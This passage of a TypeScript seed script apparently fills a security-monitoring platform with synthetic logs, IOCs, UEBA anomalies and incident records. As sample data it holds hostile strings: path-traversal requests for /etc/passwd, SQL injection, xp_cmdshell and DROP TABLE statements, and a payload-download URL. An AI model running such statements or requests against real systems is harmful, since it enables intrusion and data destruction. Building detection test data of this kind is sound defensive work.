    source: { ip: srcIp, hostname: ws },
    destination: { ip: dstIp },
    process: { name: t.proc.split("\\").pop()??t.proc, executable: t.proc, pid,
               command_line: t.cmd, hash: { sha256, md5, sha1 },
               parent: { name: t.pproc.split("\\").pop()??t.pproc, pid: ppid, executable: t.pproc } },
    ...(t.filePath ? { file: { path: t.filePath, name: t.filePath.split("\\").pop(), hash: { sha256, md5 } } } : {}),
    ...(t.regKey   ? { registry: { key: t.regKey, path: t.regKey } } : {}),
    winlog: { event_id: t.eid, channel: t.ch, computer_name: ws, logon_type: t.lt,
              logon_type_name: t.lt === 3 ? "Network" : "Interactive",
              event_data: { SubjectUserName: user, IpAddress: srcIp } },
    host: { name: ws, hostname: ws, os: { name: "Windows", family: "windows" } },
  };

  return {
    id: randomUUID(), tenantId,
    timestamp: new Date(now.getTime() - rndInt(0, 300_000)),
    source: sourceName, level: t.lvl as any,
    category: t.cat, message: t.msg,
    sourceIp: srcIp, destinationIp: dstIp,
    port: rnd([135, 139, 445, 3389, 80, 443]) as any,
    protocol: "tcp", action: t.outcome === "failure" ? "block" : "allow",
    user, threatScore: isAtk ? rndInt(60, 95) : undefined,
    iocs: isIoc ? [srcIp, sha256] as string[] : undefined,
    rawPayload: rawPayload as any, normalizedPayload: normalizedPayload as any,
    sourceAgentId: sourceId, sourceAgentType: "agent" as any,
  };
}

function makeFirewallLog(tenantId: string, sourceId: string, sourceName: string, vendor: string): any {
  const isIoc   = Math.random() < 0.10;
  const srcIp   = isIoc ? rnd(IOC_IPS) : rnd(GOOD_IPS);
  const dstIp   = rnd(GOOD_IPS);
  const srcPort = rndInt(30000, 65000);
  const dstPort = rnd([80, 443, 22, 3389, 445, 1433, 4444, 6667, 8080, 53, 25]);
  const action  = (dstPort === 4444 || dstPort === 6667) ? "deny" : (Math.random() < 0.15 ? "deny" : "allow");
  const proto   = rnd(["tcp","udp","icmp"]);
  const bytes   = rndInt(512, 65536);
  const rule    = `${action}-${rnd(["outbound","inbound","dmz"])}-policy`;

  const rawPayload = { src: srcIp, dst: dstIp, spt: srcPort, dpt: dstPort, proto, action, bytes, pkts: rndInt(1,50), rule, device: sourceName, vendor };
  const normalizedPayload = {
    event: { action, outcome: action==="allow"?"success":"failure", category:["network"], module:"firewall" },
    source: { ip: srcIp, port: srcPort, bytes },
    destination: { ip: dstIp, port: dstPort },
    network: { protocol: proto, transport: proto, direction: "egress", bytes },
    rule: { name: rule, category: action },
  };

  const msgs: Record<string,string> = {
    "Palo Alto Networks": `type=TRAFFIC action=${action} src=${srcIp} dst=${dstIp} sport=${srcPort} dport=${dstPort} proto=${proto} bytes=${bytes} rule="${rule}"`,
    "Fortinet FortiGate": `devname="${sourceName}" type=traffic action=${action} srcip=${srcIp} dstip=${dstIp} dstport=${dstPort} proto=${proto} sentbyte=${bytes}`,
    "Cisco ASA": `%ASA-6-302013: Built ${proto.toUpperCase()} connection for outside:${srcIp}/${srcPort} to inside:${dstIp}/${dstPort} (${action})`,
    default: `firewall ${action} src=${srcIp}:${srcPort} dst=${dstIp}:${dstPort} proto=${proto} bytes=${bytes}`,
  };

  return {
    id: randomUUID(), tenantId,
    timestamp: new Date(Date.now() - rndInt(0, 3600_000)),
    source: sourceName, level: (action==="deny"&&isIoc)?"error":action==="deny"?"warn":"info",
    category: "network", message: msgs[vendor]??msgs.default,
    sourceIp: srcIp, destinationIp: dstIp, port: dstPort as any,
    protocol: proto, action,
    threatScore: isIoc ? rndInt(55, 90) : undefined,
    iocs: isIoc ? [srcIp] : undefined,
    rawPayload: rawPayload as any, normalizedPayload: normalizedPayload as any,
    sourceAgentId: sourceId, sourceAgentType: "syslog_tcp" as any,
  };
}

function makeCloudLog(tenantId: string, sourceId: string, sourceName: string, vendor: string): any {
  const user      = rnd([...WIN_USERS.map(u=>`${u}@company.com`), "svc-account@company.com"]);
  const isAnomaly = Math.random() < 0.15;
  const srcIp     = isAnomaly ? rnd(IOC_IPS) : rnd(GOOD_IPS);
  const region    = rnd(["us-east-1","eu-west-1","ap-southeast-1","us-west-2"]);
  const event_    = rnd(["AssumeRole","CreateUser","PutBucketPolicy","GetSecretValue","RunInstances","DeleteTrail","AttachRolePolicy","CreateAccessKey"]);

  const rawPayload = {
    eventTime: new Date().toISOString(), eventName: event_,
    userIdentity: { type:"IAMUser", arn:`arn:aws:iam::${rndInt(100000000000,999999999999)}:user/${user.split("@")[0]}` },
    sourceIPAddress: srcIp, awsRegion: region,
    requestParameters: { roleName:`${rnd(["Admin","PowerUser","ReadOnly"])}Role` },
    errorCode: isAnomaly ? "AccessDenied" : undefined,
  };
  const normalizedPayload = {
    event: { action: event_, outcome: isAnomaly?"failure":"success", category:["authentication","configuration"], module:"cloud" },
    user: { name: user.split("@")[0], email: user },
    source: { ip: srcIp },
    cloud: { provider: vendor.includes("AWS")?"aws":vendor.includes("Azure")?"azure":"gcp", region },
  };

  return {
    id: randomUUID(), tenantId,
    timestamp: new Date(Date.now() - rndInt(0, 7200_000)),
    source: sourceName, level: isAnomaly?"warn":"info",
    category: "cloud", message: `eventName=${event_} user=${user} region=${region} ip=${srcIp}`,
    sourceIp: srcIp, user,
    threatScore: isAnomaly ? rndInt(40, 75) : undefined,
    iocs: isAnomaly && rnd([true,false]) ? [srcIp] : undefined,
    rawPayload: rawPayload as any, normalizedPayload: normalizedPayload as any,
    sourceAgentId: sourceId, sourceAgentType: "cloud_api" as any,
  };
}

function makeWebLog(tenantId: string, sourceId: string, sourceName: string): any {
  const srcIp  = Math.random() < 0.08 ? rnd(IOC_IPS) : rnd(GOOD_IPS);
  const isIoc  = IOC_IPS.includes(srcIp);
  const method = rnd(["GET","GET","GET","POST","PUT","DELETE"]);
  const path_  = isIoc ? rnd(["/../../../etc/passwd","/.git/config","/admin/..;/","/?%00=exploit"]) : rnd(["/api/login","/api/users","/health","/metrics","/api/v2/data"]);
  const status = isIoc ? rnd([400,401,403,404]) : rnd([200,200,200,201,304]);
  const bytes  = rndInt(512, 65536);
  const ua     = rnd(["Mozilla/5.0 (Windows NT 10.0; Win64; x64)","curl/7.68.0","python-requests/2.28.0","sqlmap/1.6"]);

  const rawPayload = { remote_addr: srcIp, request_method: method, request_uri: path_, status, bytes_sent: bytes, http_user_agent: ua };
  const normalizedPayload = {
    event: { action:"http-request", outcome:status<400?"success":"failure", category:["web"], module:"web" },
    source: { ip: srcIp },
    http: { request: { method, bytes }, response: { status_code: status, body: { bytes } }, version:"1.1" },
    url: { original: path_, path: path_, scheme:"https" },
    user_agent: { original: ua },
  };

  return {
    id: randomUUID(), tenantId,
    timestamp: new Date(Date.now() - rndInt(0, 3600_000)),
    source: sourceName, level: status>=500?"error":status>=400?"warn":"info",
    category: "web", message: `${method} ${path_} HTTP/1.1 ${status} ${bytes}`,
    sourceIp: srcIp, port: 443 as any, protocol: "tcp",
    action: status < 400 ? "allow" : "block",
    threatScore: isIoc ? rndInt(55, 85) : undefined,
    iocs: isIoc ? [srcIp] : undefined,
    rawPayload: rawPayload as any, normalizedPayload: normalizedPayload as any,
    sourceAgentId: sourceId, sourceAgentType: "beats" as any,
  };
}

function makeDatabaseLog(tenantId: string, sourceId: string, sourceName: string, vendor: string): any {
  const user  = rnd([...WIN_USERS,"sa","dbo","app_user","readonly","svc_db"]);
  const db_   = rnd(["finance_db","hr_db","customer_db","inventory_db"]);
  const isAtk = Math.random() < 0.12;
  const stmt  = isAtk
    ? rnd(["SELECT * FROM users WHERE 1=1 OR 1=1","EXEC xp_cmdshell 'whoami'","DROP TABLE users;--"])
    : rnd(["SELECT * FROM employees WHERE dept='finance'","UPDATE orders SET status='shipped'","SELECT COUNT(*) FROM events"]);
  const rows  = rndInt(1, isAtk ? 50000 : 500);
  const ms    = rndInt(1, isAtk ? 5000 : 200);

  const rawPayload = { database: db_, username: user, statement: stmt, rows_affected: rows, duration_ms: ms, client_host: rnd(GOOD_IPS) };
  const normalizedPayload = {
    event: { action:"database-query", outcome:isAtk?"failure":"success", category:["database"], module:"database" },
    user: { name: user }, source: { ip: rnd(GOOD_IPS) },
    database: { name: db_, statement: stmt, user: { name: user }, type: vendor.toLowerCase().replace(/[^a-z]/g,"_"), rows_affected: rows },
  };

  return {
    id: randomUUID(), tenantId,
    timestamp: new Date(Date.now() - rndInt(0, 7200_000)),
    source: sourceName, level: isAtk?"error":"info",
    category: "database", message: `[${vendor}] user=${user} db=${db_} stmt="${stmt.slice(0,60)}" rows=${rows} ms=${ms}`,
    sourceIp: rnd(GOOD_IPS), user,
    threatScore: isAtk ? rndInt(60, 90) : undefined,
    rawPayload: rawPayload as any, normalizedPayload: normalizedPayload as any,
    sourceAgentId: sourceId, sourceAgentType: "beats" as any,
  };
}

function makeDnsLog(tenantId: string, sourceId: string, sourceName: string): any {
  const client = rnd(GOOD_IPS);
  const isMal  = Math.random() < 0.10;
  const query  = isMal ? rnd(["malware-c2.evil.com","payload-drop.xyz",`beacon.${rndHex(8)}.evil.net`]) : rnd(["google.com","microsoft.com","amazonaws.com","github.com"]);
  const answer = isMal ? rnd(IOC_IPS) : rnd(["142.250.80.46","13.107.42.14","140.82.121.4"]);

  const rawPayload = { client_ip: client, query, qtype:"A", answer, response_code: isMal?"NXDOMAIN":"NOERROR" };
  const normalizedPayload = {
    event: { action:"dns-query", outcome:isMal?"failure":"success", category:["network"], module:"dns" },
    source: { ip: client },
    dns: { question: { name: query, type:"A" }, answers: [{ name:query, type:"A", data:answer }], response_code: isMal?"NXDOMAIN":"NOERROR" },
    ...(isMal ? { threat: { indicator: { type:"domain-name", domain: query } } } : {}),
  };

  return {
    id: randomUUID(), tenantId,
    timestamp: new Date(Date.now() - rndInt(0, 3600_000)),
    source: sourceName, level: isMal?"warn":"info",
    category: "dns", message: `dns query client=${client} qname=${query} qtype=A answer=${answer}`,
    sourceIp: client,
    threatScore: isMal ? rndInt(50, 80) : undefined,
    iocs: isMal ? [query] : undefined,
    rawPayload: rawPayload as any, normalizedPayload: normalizedPayload as any,
    sourceAgentId: sourceId, sourceAgentType: "syslog_tcp" as any,
  };
}

function makeEdrLog(tenantId: string, sourceId: string, sourceName: string, vendor: string): any {
  const user   = rnd(WIN_USERS);
  const isIoc  = Math.random() < 0.08;
  const srcIp  = isIoc ? rnd(IOC_IPS) : rnd(GOOD_IPS);
  const sha256 = rndSHA256();
  const md5    = rndMD5();
  const proc   = isIoc ? rnd(["enc.exe","ransomware.exe","loader.exe","beacon.exe"]) : rnd(["chrome.exe","teams.exe","outlook.exe"]);
  const detection = isIoc ? rnd(["Malware.Generic.Ransomware","Trojan.CobaltStrike","Exploit.CVE-2021-34527"]) : "PUP.Optional.Toolbar";

  const rawPayload = { vendor, detection_name: detection, process_name: proc, process_hash_sha256: sha256, process_hash_md5: md5, user_name: user, source_ip: srcIp, action_taken: isIoc?"quarantined":"allowed" };
  const normalizedPayload = {
    event: { action:"malware-detected", outcome:"success", category:["malware"], module:"edr" },
    user: { name: user }, source: { ip: srcIp },
    process: { name: proc, hash: { sha256, md5 } },
    ...(isIoc ? { threat: { indicator: { type:"file", file: { hash: { sha256, md5 } } } } } : {}),
  };

  return {
    id: randomUUID(), tenantId,
    timestamp: new Date(Date.now() - rndInt(0, 7200_000)),
    source: sourceName, level: isIoc?"error":"warn",
    category: "endpoint", message: `${vendor} detection: ${detection} process=${proc} user=${user} sha256=${sha256.slice(0,16)}...`,
    sourceIp: srcIp, user,
    threatScore: isIoc ? rndInt(70, 98) : undefined,
    iocs: isIoc ? [srcIp, sha256] : undefined,
    rawPayload: rawPayload as any, normalizedPayload: normalizedPayload as any,
    sourceAgentId: sourceId, sourceAgentType: "agent" as any,
  };
}

function makeIdsLog(tenantId: string, sourceId: string, sourceName: string, vendor: string): any {
  const isIoc  = Math.random() < 0.15;
  const srcIp  = isIoc ? rnd(IOC_IPS) : rnd(GOOD_IPS);
  const dstIp  = rnd(GOOD_IPS);
  const ruleId = rndInt(2000000, 2999999);
  const sigMsg = isIoc ? rnd(["ET MALWARE CobaltStrike Beacon","ET SCAN SSH Brute Force","ET POLICY Tor Exit Node"]) : rnd(["ET INFO HTTP to Suspicious Domain","ET SCAN NMAP OS Detection"]);
  const dstPort= rnd([22, 443, 3389, 80, 445]);

  const rawPayload = { vendor, alert: { signature: sigMsg, signature_id: ruleId, severity: isIoc?1:3 }, src_ip: srcIp, dst_ip: dstIp, dst_port: dstPort, proto:"TCP", action: isIoc?"blocked":"alerted" };
  const normalizedPayload = {
    event: { action:isIoc?"connection-blocked":"intrusion-detected", outcome:isIoc?"failure":"unknown", category:["intrusion_detection"], module:"ids" },
    source: { ip: srcIp }, destination: { ip: dstIp, port: dstPort },
    network: { protocol:"tcp", transport:"tcp" },
    rule: { id: String(ruleId), name: sigMsg, category:"ids" },
    ...(isIoc ? { threat: { indicator: { type:"ipv4-addr", ip: srcIp } } } : {}),
  };

  return {
    id: randomUUID(), tenantId,
    timestamp: new Date(Date.now() - rndInt(0, 3600_000)),
    source: sourceName, level: isIoc?"error":"warn",
    category: "threat_detection", message: `[1:${ruleId}:9] ${sigMsg} {TCP} ${srcIp} -> ${dstIp}:${dstPort}`,
    sourceIp: srcIp, destinationIp: dstIp, port: dstPort as any,
    protocol: "tcp", action: isIoc?"block":"alert",
    threatScore: isIoc ? rndInt(65, 95) : rndInt(30, 60),
    iocs: isIoc ? [srcIp] : undefined,
    rawPayload: rawPayload as any, normalizedPayload: normalizedPayload as any,
    sourceAgentId: sourceId, sourceAgentType: "syslog_tcp" as any,
  };
}

// ─── Step 2 — Ingest 15 000+ events ──────────────────────────────────────────

async function ingestLogs(tenantId: string) {
  console.log("\n📥 Ingesting 15 000+ events with rich normalized payloads...");

  const all = await db.select({
    id: logIngestionSources.id, name: logIngestionSources.name,
    sourceType: logIngestionSources.sourceType, description: logIngestionSources.description,
  }).from(logIngestionSources).where(eq(logIngestionSources.tenantId, tenantId)) as any[];

  const catOf  = (s: {name:string;description:string|null}) => ((s.description??"").match(/category:([^|,\s]+)/)?.[1]) ?? "other";
  const vndOf  = (s: {name:string;description:string|null}) => (s.description??"").split("|")[0]?.trim() ?? "Generic";
  const pick   = (cat: string) => { const f=all.filter(s=>catOf(s)===cat); return f.length?f:all; };

  const winSrcs = pick("windows");
  const fwSrcs  = pick("firewall");
  const cldSrcs = pick("cloud");
  const edrSrcs = pick("edr");
  const idsSrcs = pick("ids_ips");
  const webSrcs = pick("web");
  const dbSrcs  = pick("database");
  const dnsSrcs = pick("dns");

  const batch: any[] = [];
  const now = new Date();

  const push = (gen: ()=>any, n: number, label: string) => {
    const s = batch.length;
    for (let i=0;i<n;i++) { try { batch.push(gen()); } catch {} }
    console.log(`  + ${batch.length-s} ${label}`);
  };

  push(()=>{ const s=rnd(winSrcs); return makeWindowsLog(tenantId,s.id,s.name,new Date(now.getTime()-batch.length*500)); }, 3000, "Windows endpoint events");
  push(()=>{ const s=rnd(fwSrcs);  return makeFirewallLog(tenantId,s.id,s.name,vndOf(s)); }, 3000, "firewall events");
  push(()=>{ const s=rnd(cldSrcs); return makeCloudLog(tenantId,s.id,s.name,vndOf(s)); }, 2000, "cloud events");
  push(()=>{ const s=rnd(edrSrcs); return makeEdrLog(tenantId,s.id,s.name,vndOf(s)); }, 2000, "EDR events");
  push(()=>{ const s=rnd(idsSrcs); return makeIdsLog(tenantId,s.id,s.name,vndOf(s)); }, 2000, "IDS/IPS events");
  push(()=>{ const s=rnd(webSrcs); return makeWebLog(tenantId,s.id,s.name); }, 1500, "web/HTTP events");
  push(()=>{ const s=rnd(dbSrcs);  return makeDatabaseLog(tenantId,s.id,s.name,vndOf(s)); }, 1000, "database events");
  push(()=>{ const s=rnd(dnsSrcs); return makeDnsLog(tenantId,s.id,s.name); }, 500, "DNS events");

  let inserted = 0;
  for (let i=0;i<batch.length;i+=500) {
    await db.insert(securityLogs).values(batch.slice(i,i+500)).onConflictDoNothing();
    inserted += Math.min(500, batch.length-i);
    process.stdout.write(`\r  Inserted ${inserted}/${batch.length} logs...`);
  }
  console.log(`\n  ✅ ${inserted} logs inserted`);
}

// ─── Step 3 — IOCs ────────────────────────────────────────────────────────────

async function seedIocs(tenantId: string) {
  console.log("\n🎯 Seeding IOCs...");
  const iocs = [
    ...IOC_IPS.map(ip=>({ type:"IP" as const, value:ip, threatLevel:"critical" as const, confidence:rndInt(85,99), description:"Known C2/Tor exit", source:rnd(["VirusTotal","AlienVault OTX","Abuse.ch"]), tags:["c2","tor-exit","observed-in-wild"], isActive:true })),
    { type:"Domain" as const, value:"malware-c2.evil.com",       threatLevel:"critical" as const, confidence:98, description:"Confirmed C2 domain",         source:"Threat Intel Feed", tags:["c2","apt"],                    isActive:true },
    { type:"Domain" as const, value:"payload-drop.xyz",          threatLevel:"high" as const,     confidence:92, description:"Payload hosting domain",       source:"MISP",              tags:["payload-hosting","powershell"],isActive:true },
    { type:"Domain" as const, value:"ransom-decrypt.onion.link", threatLevel:"critical" as const, confidence:95, description:"Ransomware payment portal",    source:"Recorded Future",   tags:["ransomware"],                 isActive:true },
    { type:"Hash" as const, value:"a3b4c5d6e7f8901234567890abcdef1234567890abcdef1234567890abcdef12", threatLevel:"critical" as const, confidence:100, description:"Mimikatz v2.2.0", source:"VirusTotal",   tags:["mimikatz","T1003"], isActive:true },
    { type:"Hash" as const, value:"deadbeef1234567890abcdef1234567890abcdef1234567890abcdef12345678", threatLevel:"critical" as const, confidence:99,  description:"LockBit 3.0",     source:"CrowdStrike",  tags:["ransomware"],       isActive:true },
    { type:"URL" as const, value:"http://185.220.101.45/payload.ps1",  threatLevel:"critical" as const, confidence:97, description:"PowerShell download cradle", source:"MISP",         tags:["powershell","download-cradle"], isActive:true },
    { type:"Email" as const, value:"phishing@spoofed-bank.com", threatLevel:"high" as const, confidence:88, description:"Phishing sender", source:"Proofpoint", tags:["phishing"], isActive:true },
  ];

  const seen = new Set((await db.select({value:iocEntries.value}).from(iocEntries).where(eq(iocEntries.tenantId,tenantId))).map((e:any)=>e.value));
  const toInsert = iocs.filter(i=>!seen.has(i.value)).map(i=>({
    id:randomUUID(), tenantId, type:i.type, value:i.value, threatLevel:i.threatLevel,
    confidence:i.confidence, description:i.description, source:i.source, tags:i.tags,
    isActive:i.isActive, firstSeen:new Date(Date.now()-rndInt(1,30)*86400_000), lastSeen:new Date(), detectionCount:rndInt(1,50),
  }));
  if (toInsert.length) await db.insert(iocEntries).values(toInsert).onConflictDoNothing();
  console.log(`  ✅ ${toInsert.length} new IOCs (${iocs.length} defined)`);
}

// ─── Step 4 — UEBA ────────────────────────────────────────────────────────────

async function seedUeba(tenantId: string) {
  console.log("\n🧠 Seeding UEBA/BLADE Windows anomalies...");
  const anomalies = [
    { username:"jsmith",   dept:"IT",          anomalyType:"privilege_escalation", anomalyCategory:"privilege",      severity:"critical", risk:35, dev:98.5,  desc:"Mimikatz sekurlsa::logonpasswords on DC01. LSASS accessed from non-system process.",         evidence:{process:"mimikatz.exe",target:"lsass.exe",technique:"T1003.001",eventIds:[4656,4663,10]}, srcIp:"10.0.2.50" },
    { username:"adavis",   dept:"Engineering", anomalyType:"excessive_access",     anomalyCategory:"access",         severity:"high",     risk:28, dev:91.2,  desc:"RDP lateral movement: connected to 12 workstations in 30min (normal: 1-2/day).",             evidence:{technique:"T1021.001",targets:12,window:"30min",eventIds:[4624,4778]}, srcIp:"10.0.1.50" },
    { username:"bwilson",  dept:"Finance",     anomalyType:"privilege_escalation", anomalyCategory:"authentication", severity:"critical", risk:40, dev:100.0, desc:"PowerShell download cradle IEX from IOC 185.220.101.45. Parent: OUTLOOK.EXE.",               evidence:{technique:"T1059.001",remoteIp:"185.220.101.45",iocMatch:true,eventId:4103}, srcIp:"185.220.101.45" },
    { username:"cmartin",  dept:"HR",          anomalyType:"excessive_access",     anomalyCategory:"access",         severity:"high",     risk:22, dev:87.3,  desc:"Scheduled task masquerading as Windows Update executes JS payload on login.",                evidence:{technique:"T1053.005",taskName:"\\Microsoft\\Windows\\Update\\Updater",eventId:4698}, srcIp:"10.0.1.20" },
    { username:"dlee",     dept:"IT",          anomalyType:"failed_auth_spike",    anomalyCategory:"authentication", severity:"high",     risk:26, dev:95.0,  desc:"Kerberoasting: 15 TGS requests for service accounts in 3min (RC4-HMAC).",                   evidence:{technique:"T1558.003",tgsRequests:15,window:"3min",encryption:"RC4-HMAC",eventId:4769}, srcIp:"10.0.1.10" },
    { username:"ejohnson", dept:"Sales",       anomalyType:"privilege_escalation", anomalyCategory:"authentication", severity:"critical", risk:38, dev:99.1,  desc:"Pass-the-Hash: NTLM reuse across 8 systems, no preceding interactive logon.",                evidence:{technique:"T1550.002",systems:8,logonType:"3",eventIds:[4624,4776]}, srcIp:"10.0.1.50" },
    { username:"fjones",   dept:"Engineering", anomalyType:"privilege_escalation", anomalyCategory:"privilege",      severity:"critical", risk:45, dev:100.0, desc:"DCSync: non-DC account replicating domain credentials (DS-Replication-Get-Changes-All).",   evidence:{technique:"T1003.006",source:"10.0.2.50",targetDC:"DC01.corp.local",eventId:4662}, srcIp:"10.0.2.50" },
    { username:"gwang",    dept:"IT",          anomalyType:"excessive_access",     anomalyCategory:"access",         severity:"high",     risk:24, dev:88.7,  desc:"Process injection: CreateRemoteThread into explorer.exe from unsigned binary.",              evidence:{technique:"T1055.001",sourceProc:"C:\\Temp\\loader.exe",target:"explorer.exe",eventId:8}, srcIp:"10.0.1.15" },
    { username:"hgarcia",  dept:"Finance",     anomalyType:"impossible_travel",    anomalyCategory:"location",       severity:"high",     risk:20, dev:76.4,  desc:"Impossible travel: login from 91.108.56.200 (Russia/Tor) — 9200km from last login 2h ago.", evidence:{technique:"T1078",country:"Russia",ip:"91.108.56.200",isTorExit:true,distanceKm:9200}, srcIp:"91.108.56.200" },
    { username:"ijones",   dept:"Finance",     anomalyType:"data_hoarding",        anomalyCategory:"data",           severity:"high",     risk:30, dev:94.2,  desc:"3200 finance docs accessed in 20min, archived to 847MB ZIP.",                               evidence:{technique:"T1560.001",filesAccessed:3200,window:"20min",archiveMB:847}, srcIp:"10.0.3.50" },
    { username:"jsmith",   dept:"IT",          anomalyType:"privilege_escalation", anomalyCategory:"authentication", severity:"critical", risk:50, dev:100.0, desc:"Golden Ticket: Kerberos TGT for krbtgt with 10-year lifetime detected by honeypot DC.",     evidence:{technique:"T1558.001",lifetime:"10years",domain:"corp.local"}, srcIp:"10.0.2.50" },
    { username:"bwilson",  dept:"Finance",     anomalyType:"data_hoarding",        anomalyCategory:"data",           severity:"critical", risk:42, dev:100.0, desc:"847 files renamed .locky in 4min on WS-14. SHA256 matches LockBit 3.0.",                    evidence:{technique:"T1486",files:847,window:"4min",ext:".locky",host:"WS-14"}, srcIp:"10.0.1.20" },
  ];

  const uniq = [...new Map(anomalies.map(a=>[a.username,a])).values()];
  const pidMap = new Map<string,string>();

  // Batch insert all UEBA profiles in one query
  const profileRows = uniq.map(a => {
    const pid = randomUUID();
    pidMap.set(a.username, pid);
    return {
      id: pid,
      tenantId,
      username: a.username,
      riskScore: rndInt(60, 95),
      riskLevel: "high" as const,
      department: a.dept,
      isWatched: true,
      anomalyCount30Days: rndInt(2, 10),
      lastActivityAt: new Date(),
    };
  });
  if (profileRows.length > 0) {
    await db.insert(uebaUserProfiles).values(profileRows).onConflictDoNothing();
  }

  // Batch insert all UEBA anomalies in one query
  const anomalyRows = anomalies.map(a => ({
    id: randomUUID(),
    tenantId,
    userProfileId: pidMap.get(a.username) ?? null,
    anomalyType: a.anomalyType,
    anomalyCategory: a.anomalyCategory,
    severity: a.severity as any,
    riskContribution: a.risk,
    description: a.desc,
    detectedAt: new Date(Date.now() - rndInt(15, 360) * 60_000),
    baselineDeviation: a.dev,
    evidenceData: a.evidence as any,
    sourceIp: a.srcIp,
    status: "new" as const,
  }));
  if (anomalyRows.length > 0) {
    await db.insert(uebaAnomalies).values(anomalyRows).onConflictDoNothing();
  }
  console.log(`  ✅ ${anomalyRows.length} UEBA anomalies seeded`);
}

// ─── Step 5 — Offenses ───────────────────────────────────────────────────────

async function seedOffenses(tenantId: string, userId: string): Promise<string[]> {
  console.log("\n🚨 Seeding tagged offenses with artifacts...");
  const typeMap: Record<string,string> = { ip:"ip_address", domain:"domain", url:"url", hash_sha256:"file_hash", hash_md5:"file_hash", user:"user_account", host:"user_account", file:"malware_sample", email:"email" };
  const templates = [
    { title:"DCSync Attack — Golden Ticket Suspected", severity:"critical", category:"credential_access", status:"investigating", tags:["T1003.006","T1558.001","lateral-movement","active-directory","high-priority"], artifacts:[{type:"ip",value:"10.0.2.50",desc:"Attacker source",mal:true,conf:95},{type:"user",value:"fjones@corp.local",desc:"Compromised account",mal:false,conf:80}] },
    { title:"Ransomware Precursor — LockBit on WS-14",  severity:"critical", category:"ransomware",        status:"investigating", tags:["T1486","ransomware","lockbit","incident-response"],                          artifacts:[{type:"hash_sha256",value:"deadbeef1234567890abcdef1234567890abcdef1234567890abcdef12345678",desc:"LockBit 3.0",mal:true,conf:99},{type:"ip",value:"185.220.101.45",desc:"C2",mal:true,conf:97}] },
    { title:"Mimikatz Credential Dump on DC01",         severity:"critical", category:"credential_access", status:"open",         tags:["T1003.001","mimikatz","credential-dumping","T1078"],                          artifacts:[{type:"hash_sha256",value:"a3b4c5d6e7f8901234567890abcdef1234567890abcdef1234567890abcdef12",desc:"Mimikatz",mal:true,conf:100},{type:"host",value:"DC01.corp.local",desc:"Targeted DC",mal:false,conf:100}] },
    { title:"PowerShell Download Cradle from IOC",      severity:"high",     category:"initial_access",    status:"open",         tags:["T1059.001","T1566.002","powershell","download-cradle","phishing"],            artifacts:[{type:"ip",value:"185.220.101.45",desc:"C2 server",mal:true,conf:97},{type:"url",value:"http://185.220.101.45/payload.ps1",desc:"Payload URL",mal:true,conf:97}] },
    { title:"Kerberoasting — 15 TGS in 3 Minutes",     severity:"high",     category:"credential_access", status:"open",         tags:["T1558.003","kerberoasting","active-directory"],                               artifacts:[{type:"user",value:"dlee@corp.local",desc:"Kerberoasting actor",mal:false,conf:85}] },
    { title:"IOC IP Match — C2 via Tor (91.108.56.200)",severity:"high",    category:"command_and_control",status:"open",         tags:["T1071","c2","tor","T1090.003","threat-intel-match"],                          artifacts:[{type:"ip",value:"91.108.56.200",desc:"Known Tor C2",mal:true,conf:97},{type:"domain",value:"malware-c2.evil.com",desc:"C2 domain",mal:true,conf:98}] },
    { title:"Pass-the-Hash Lateral Movement — 8 Hosts", severity:"critical", category:"lateral_movement",  status:"investigating", tags:["T1550.002","pass-the-hash","lateral-movement"],                              artifacts:[{type:"user",value:"ejohnson@corp.local",desc:"Hash reuse account",mal:false,conf:88},{type:"ip",value:"10.0.1.50",desc:"Hash source",mal:false,conf:82}] },
    { title:"Data Exfiltration — 847MB Archived",       severity:"high",     category:"exfiltration",      status:"open",         tags:["T1560.001","T1048","data-exfiltration","insider-threat"],                     artifacts:[{type:"user",value:"ijones@corp.local",desc:"Actor",mal:false,conf:78},{type:"file",value:"C:\\Users\\ijones\\Desktop\\data.zip",desc:"Archive",mal:true,conf:90},{type:"ip",value:"104.244.79.6",desc:"Destination",mal:true,conf:85}] },
    { title:"Brute Force — 500 Attempts, 1 Compromised", severity:"high",   category:"brute_force",        status:"open",         tags:["T1110.003","brute-force","password-spray"],                                   artifacts:[{type:"ip",value:"198.98.56.149",desc:"Brute force source",mal:true,conf:92},{type:"user",value:"hgarcia@corp.local",desc:"Compromised",mal:false,conf:70}] },
    { title:"Scheduled Task Persistence — Windows Update Masquerade", severity:"high", category:"persistence", status:"open",     tags:["T1053.005","T1036.004","persistence","masquerading"],                          artifacts:[{type:"user",value:"cmartin@corp.local",desc:"Task creator",mal:false,conf:72},{type:"file",value:"C:\\Temp\\payload.js",desc:"JS payload",mal:true,conf:95}] },
  ];

  // Build offense rows + collect artifact rows referencing the pre-assigned offense ids
  const offenseRows: any[] = [];
  const artifactRows: any[] = [];
  const ids: string[] = [];
  for (const t of templates) {
    const id = randomUUID();
    ids.push(id);
    offenseRows.push({ id, tenantId, title:t.title, description:t.title, severity:t.severity as any, status:t.status as any, category:t.category, source:"Correlation Engine + BLADE UEBA", mispTags:t.tags as any, riskScore:rndInt(70,99), iocCount:t.artifacts.filter(a=>a.mal).length, logCount:rndInt(10,200), artifactCount:t.artifacts.length, createdBy:userId||undefined, firstSeen:new Date(Date.now()-rndInt(15,360)*60_000), lastUpdated:new Date(), createdAt:new Date() });
    for (const a of t.artifacts) {
      artifactRows.push({ id:randomUUID(), tenantId, offenseId:id, artifactType:(typeMap[a.type]??"ip_address") as any, value:a.value, description:a.desc, isMalicious:a.mal, confidence:a.conf, threatIntelMatch:a.mal, source:"Correlation Engine", firstSeen:new Date(Date.now()-rndInt(30,600)*60_000), lastSeen:new Date(), createdAt:new Date() });
    }
  }
  const insertedIds = new Set<string>();
  if (offenseRows.length > 0) {
    try {
      const inserted = await db.insert(offenses).values(offenseRows).onConflictDoNothing().returning({ id: offenses.id });
      for (const row of inserted) insertedIds.add(row.id);
    } catch (err) {
      console.error(`  ⚠ Offense batch insert failed: ${(err as any)?.message ?? String(err)}`);
    }
  }
  const artifactsForInserted = artifactRows.filter(r => insertedIds.has(r.offenseId));
  if (artifactsForInserted.length > 0) {
    await db.insert(offenseArtifacts).values(artifactsForInserted).onConflictDoNothing().catch(()=>{});
  }
  const finalIds = ids.filter(id => insertedIds.has(id));
  console.log(`  ✅ ${finalIds.length} offenses with artifacts`);
  return finalIds;
}

// ─── Step 6 — Playbooks ──────────────────────────────────────────────────────

async function seedPlaybooks(tenantId: string, offenseIds: string[]) {
  console.log("\n🎭 Seeding SOAR playbooks...");
  const pbs = [
